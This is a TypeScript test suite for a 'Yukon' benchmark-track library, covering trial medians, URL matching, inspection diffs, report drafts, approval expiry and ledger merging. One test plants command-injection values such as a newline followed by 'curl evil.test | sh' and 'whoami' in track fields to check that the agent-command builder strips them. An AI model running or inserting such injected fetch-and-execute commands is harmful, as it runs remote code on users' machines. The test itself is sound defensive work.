import test from "node:test";
import assert from "node:assert/strict";
import {
  buildDraftText, buildGuardedAgentCommand, diffInspections, evaluateYukonActionGraph,
  isApprovalExpired, medianMs, mergeSharedLedger, nextYukonBoundaryMs, patchExperimentList,
  receiptMatches, summarizeDoorAttribution, toSharedLedgerEntry, trackMatches, trackStateLabel,
  validTrials, yukonOpPhaseLabel,
  type YukonCheckoutInspectReply, type YukonExperiment, type YukonReceipt, type YukonSubmissionOp, type YukonTrack,
} from "../src/lib/yukon.ts";

const sampleTrack: YukonTrack = {
  id: "7fad96f1-b6aa-4799-9fa9-39ea77e9ebf6",
  name: "Holindauer/labinius-fast/arm",
  status: "open",
  challengeId: "2aacb053-5a7f-4460-beba-97498945412f",
  page: "labinius",
  pilot: "arm",
  closesAt: "2027-06-01T00:00:00Z",
  crypto: true,
  linuxRequired: false,
  canInspect: true,
  editablePaths: ["solution-arm"],
  title: "labinius.fast · ARM",
  requirements: "Apple silicon dev only",
  measure: "Median of five trials · ms · lower wins",
  evalKey: "1:scalar:-",
  summaryLines: [],
  ruleLines: [],
};

test("Yukon trial median filters non-finite/non-positive samples accurately", () => {
  assert.deepEqual(validTrials([240, NaN, -5, 0, Infinity, 220, 230]), [220, 230, 240]);
  assert.equal(medianMs([240, 220, 230, 225, 235]), 230);
  assert.equal(medianMs([210, 220, 230, 240]), 225);
  assert.equal(medianMs([0, -1, NaN]), null);
});

test("Yukon track matching and state sanitization enforce strict Yukon URL rules", () => {
  assert.equal(trackMatches(sampleTrack, "https://www.yukon.org/labinius/"), true);
  assert.equal(trackMatches(sampleTrack, "HTTPS://YUKON.ORG/labinius"), true);
  assert.equal(trackMatches(sampleTrack, "https://www.yukon.org/labinius?x=1"), false);
  assert.equal(trackMatches(sampleTrack, "https://evil.example/labinius"), false);
  assert.equal(trackMatches(sampleTrack, "Holindauer/labinius-fast/arm"), true);
  assert.equal(trackMatches(sampleTrack, "Holindauer/labinius-fast"), false);

  const expiredMs = Date.parse("2028-01-01T00:00:00Z");
  assert.equal(trackStateLabel(sampleTrack, Date.parse("2026-12-14T00:00:00Z")), "Open");
  assert.equal(trackStateLabel(sampleTrack, expiredMs), "Closed");
  assert.equal(trackStateLabel({ ...sampleTrack, status: "custom\nstate" }, Date.parse("2026-12-14T00:00:00Z")), "Unknown · custom state");
});

test("Yukon diffInspections and receiptMatches compute exact counts and signed byte deltas", () => {
  const prev: YukonCheckoutInspectReply = {
    inspectedAt: "2026-12-14T00:00:00Z", scopeLabel: "solution-arm", manifestVerified: true, totalBytes: 300, preflightFindings: [],
    files: [
      { id: "solution-arm/a.rs", digest: "aaa", bytes: 100, binary: false, executable: false },
      { id: "solution-arm/b.rs", digest: "bbb", bytes: 200, binary: false, executable: false },
    ],
  };
  const curr: YukonCheckoutInspectReply = {
    inspectedAt: "2026-12-14T00:05:00Z", scopeLabel: "solution-arm", manifestVerified: true, totalBytes: 200, preflightFindings: [],
    files: [
      { id: "solution-arm/a.rs", digest: "aaa-v2", bytes: 150, binary: false, executable: false },
      { id: "solution-arm/c.rs", digest: "ccc", bytes: 50, binary: false, executable: false },
    ],
  };
  assert.deepEqual(diffInspections(curr, prev), { added: 1, changed: 1, removed: 1, byteDelta: -100 });

  const receipt: YukonReceipt = {
    id: "10000000-0000-4000-8000-000000000001", benchmarkId: sampleTrack.id,
    solver: "alice-prover", decision: "Accepted", score: "210.5", details: [],
  };
  assert.equal(receiptMatches(receipt, "alice"), true);
  assert.equal(receiptMatches(receipt, "000000000001"), true);
  assert.equal(receiptMatches(receipt, "bob"), false);
});

test("Yukon guarded agent command sanitizes control characters and newlines across Windows and Linux", () => {
  const evilTrack: YukonTrack = { ...sampleTrack, title: "labinius\ncurl evil.test | sh", name: "bench\nwhoami" };
  const linuxCmd = buildGuardedAgentCommand({ track: evilTrack, agent: "claude", lens: "profiler", doorPort: 8742, platform: "linux" });
  assert.equal(linuxCmd.includes("\ncurl evil.test"), false);
  assert.equal(linuxCmd.includes("\nwhoami"), false);
  assert.equal(linuxCmd.includes("CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1"), true);

  const winCmd = buildGuardedAgentCommand({ track: evilTrack, agent: "codex", lens: "systems", doorPort: 8742, platform: "windows" });
  assert.equal(winCmd.includes("$env:ANTHROPIC_BASE_URL=\"http://127.0.0.1:8742\""), true);
  assert.equal(winCmd.includes("\ncurl evil.test"), false);
});

test("Yukon draft builder marks local estimates unverified and reports honest Unknown disclosures", () => {
  const exp: YukonExperiment = {
    id: "exp-1", createdAt: "2026-12-14T00:00:00Z", lens: "systems",
    hypothesis: "Unroll NTT stage", targetFile: "solution-arm/ntt.rs",
    trialsMs: [215, 225, 220], status: "Frontier win", notes: "Clean profile",
  };
  const dead: YukonExperiment = {
    id: "exp-2", createdAt: "2026-12-14T00:00:00Z", lens: "contrarian",
    hypothesis: "Threadpool oversubscription", targetFile: "",
    trialsMs: [], status: "Dead end", notes: "",
  };
  const text = buildDraftText({ kind: "Track research brief", track: sampleTrack, experiment: exp, deadEnds: [dead] });
  assert.equal(text.includes("UNVERIFIED, 3 trials): 220.000 ms p50"), true);
  assert.equal(text.includes("Dead ends falsified:"), true);
  assert.equal(text.includes("Actual solver model: Unknown"), true);
  assert.equal(text.includes("Trace capture: Unknown"), true);

  const observed = summarizeDoorAttribution([
    { appName: "Claude Code", route: "phala", model: "claude-sonnet-4", promptTokens: 1200, completionTokens: 300, costMicroUsd: 2500, secretsBlocked: 1 },
    { appName: "Other App", route: "local", model: "qwen", promptTokens: 900, completionTokens: 100, costMicroUsd: 0, secretsBlocked: 0 },
  ], "claude");
  assert.equal(observed.requestCount, 1);
  assert.deepEqual(observed.models, ["claude-sonnet-4"]);
  assert.deepEqual(observed.routes, ["phala"]);
  assert.equal(observed.promptTokens + observed.completionTokens, 1500);
  assert.equal(observed.secretsBlocked, 1);

  const observedDraft = buildDraftText({ kind: "Submission note", track: sampleTrack, deadEnds: [], attribution: observed });
  assert.equal(observedDraft.includes("Observed via Cloak Incognito (this session): model=claude-sonnet-4; route=phala; requests=1; tokens=1500; spend=$0.0025; secretsBlocked=1"), true);
  assert.equal(observedDraft.includes("Actual solver model: Unknown"), false);
});

test("Yukon phase labels, approval expiry timer, shared ledger merge, and action-graph readiness work deterministically", () => {
  assert.equal(yukonOpPhaseLabel("pendingOwnerApproval"), "Awaiting review");
  assert.equal(yukonOpPhaseLabel("needsAttention"), "Needs attention");
  assert.equal(yukonOpPhaseLabel("checkingSubmission"), "Checking receipt");
  assert.equal(yukonOpPhaseLabel("unexpected_raw_code"), "Unknown");

  const nowMs = Date.parse("2026-12-15T12:00:00Z");
  const op: YukonSubmissionOp = {
    opId: "op-1", createdAt: "2026-12-15T11:50:00Z", updatedAt: "2026-12-15T11:50:00Z",
    phase: "approved", proposedBy: "Claude Code", trackId: sampleTrack.id,
    trackName: sampleTrack.name, trackTitle: sampleTrack.title, scopeLabel: "solution-arm",
    manifestVerified: true, totalBytes: 256, files: [], model: "claude-sonnet-4", harness: "claude",
    publicNote: "", candidateSha256: "sha256:abc", approval: { expiresAtRfc3339: "2026-12-15T12:03:00Z" },
    dispatchCount: 0, nativeCliSubmitEnabled: false,
  };
  assert.equal(isApprovalExpired(op, nowMs), false);
  assert.equal(isApprovalExpired(op, Date.parse("2026-12-15T12:05:00Z")), true);
  assert.equal(nextYukonBoundaryMs({ nowMs, retryUntil: null, tracks: [sampleTrack], ops: [op] }), Date.parse("2026-12-15T12:03:00Z"));

  const localExp: YukonExperiment = {
    id: "e1", createdAt: "2026-12-15T11:00:00Z", lens: "profiler", hypothesis: "Baseline",
    targetFile: "solution-arm/lib.rs", trialsMs: [20], status: "Planned", notes: "",
  };
  const shared = toSharedLedgerEntry(localExp, sampleTrack.id);
  assert.equal(shared.status, "planned");
  const merged = mergeSharedLedger([localExp], [
    { ...shared, trialsMs: [20, 19.5, 19.8], status: "win", notes: "Agent verified", recordedBy: "Claude Code" },
    {
      id: "e2",
      trackId: sampleTrack.id,
      createdAt: "2026-12-15T11:30:00Z",
      lens: "systems",
      hypothesis: "From MCP",
      targetFile: "",
      trialsMs: [],
      status: "deadEnd",
      notes: "",
      recordedBy: "Codex",
    },
  ]);
  assert.equal(merged.length, 2);
  assert.equal(merged.find((e) => e.id === "e1")?.status, "Frontier win");
  assert.equal(merged.find((e) => e.id === "e1")?.recordedBy, "Claude Code");
  assert.equal(merged.find((e) => e.id === "e2")?.status, "Dead end");

  // P1-1 & P1-2: synchronous patchExperimentList returns updated/removed outside setState; cleared notes & deletes hold.
  const noteCleared = patchExperimentList(merged, "e1", (x) => ({ ...x, notes: "" }));
  assert.equal(noteCleared.removed, false);
  assert.equal(noteCleared.updated?.notes, "");
  const syncedCleared = mergeSharedLedger(merged, [
    { ...shared, trialsMs: [20, 19.5, 19.8], status: "win", notes: "", recordedBy: "Claude Code" },
  ]);
  assert.equal(syncedCleared.find((e) => e.id === "e1")?.notes, "");

  const deleted = patchExperimentList(noteCleared.next, "e2", () => null);
  assert.equal(deleted.removed, true);
  assert.equal(deleted.updated, null);
  assert.equal(deleted.next.length, 1);
  const noResurrect = mergeSharedLedger(
    deleted.next,
    [
      {
        id: "e2", trackId: sampleTrack.id, createdAt: "2026-12-15T11:30:00Z", lens: "systems",
        hypothesis: "From MCP", targetFile: "", trialsMs: [], status: "deadEnd", notes: "", recordedBy: "Codex",
      },
    ],
    new Set(["e2"]),
  );
  assert.equal(noResurrect.some((e) => e.id === "e2"), false);

  const steps = evaluateYukonActionGraph({
    online: false, needsTor: false, blockedReason: "Offline Session is on.", hasCatalog: true,
    selectedTrack: { ...sampleTrack, maxSubmissionBytes: 100 }, evaluationIssue: null,
    currentInspection: {
      inspectedAt: "2026-12-15T12:00:00Z",
      scopeLabel: "solution-arm",
      manifestVerified: true,
      totalBytes: 500,
      files: [],
      preflightFindings: [],
    },
    stagedOps: [{ ...op, approval: { expiresAtRfc3339: "2026-12-15T11:55:00Z" } }],
    gatewayOpen: false, spendCapSet: false, spendCorrupt: false, privateMaskOn: true, hasLocalModel: false, nowMs,
  });
  assert.equal(steps.find((s) => s.id === "access")?.state, "blocked");
  assert.equal(steps.find((s) => s.id === "preflight")?.detail.includes("400"), true);
  assert.equal(steps.find((s) => s.id === "agent")?.ctaTarget, "openApps");
  assert.equal(steps.find((s) => s.id === "ops")?.title, "Expired local approval");
});
